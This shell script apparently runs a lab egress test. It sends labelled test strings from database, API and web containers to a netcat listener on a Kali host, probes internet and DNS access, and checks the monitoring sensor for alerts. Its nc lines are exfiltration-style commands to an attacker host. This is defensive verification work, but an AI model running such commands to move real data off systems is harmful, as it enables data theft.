#!/bin/sh
# Close-out, network exfiltration: can a compromised server push data OUT?
P=4dd82f1f-b51e-4caa-bbc6-e2606f241f0d
M=GNS3.mon-01.$P; K=GNS3.kali-01.$P
KALI=$(docker exec "$K" sh -c "ip -4 addr show eth0 | sed -n 's/.*inet \([0-9.]*\).*/\1/p'" | head -1)
echo "kali-01 is $KALI"
health() { docker exec "$M" sh -c 'wget -q -O- http://127.0.0.1:8088/health 2>/dev/null || cat /var/lib/plutus-mon/health.json 2>/dev/null' | head -c 300; echo; }
echo "sensor before: $(health)"
docker exec -d "$K" sh -c 'timeout 120 nc -l -p 4444 > /tmp/exfil-received.txt 2>/dev/null' 2>/dev/null
sleep 1
try() { # container, label, command
  t0=$(date +%s.%N)
  out=$(docker exec "GNS3.$1.$P" sh -c "$3" 2>&1 | tail -1 | cut -c1-80)
  t1=$(date +%s.%N)
  printf '  %-7s %-26s %-6s %s\n' "$1" "$2" "$(echo "$t1 - $t0" | bc 2>/dev/null | cut -c1-4)s" "${out:-no output}"
}
for c in db-01 api-01 web-01; do
  try $c "internet 1.1.1.1:443"  "timeout 6 nc -z -w 5 1.1.1.1 443 && echo CONNECTED || echo blocked"
  try $c "DNS via 8.8.8.8"       "timeout 6 nslookup plutus-exfil-test.example 8.8.8.8 >/dev/null 2>&1 && echo ANSWERED || echo blocked"
  try $c "kali-01:4444 (DMZ)"    "echo exfil-test-$c | timeout 6 nc -w 5 $KALI 4444 && echo SENT || echo blocked"
done
sleep 2
echo "kali-01 received: [$(docker exec "$K" sh -c 'cat /tmp/exfil-received.txt 2>/dev/null' | tr '\n' ' ')]"
echo "sensor after:  $(health)"
echo "== correlator incidents in the last 3 minutes"
docker exec -e MON_DATA=/var/lib/plutus-mon "$M" sh -c 'tail -n 20 /var/lib/plutus-mon/incidents.jsonl 2>/dev/null' | awk -v now=$(date +%s) -F'"t_first_event": ' '{print}' | tail -5 | cut -c1-200
echo DONE
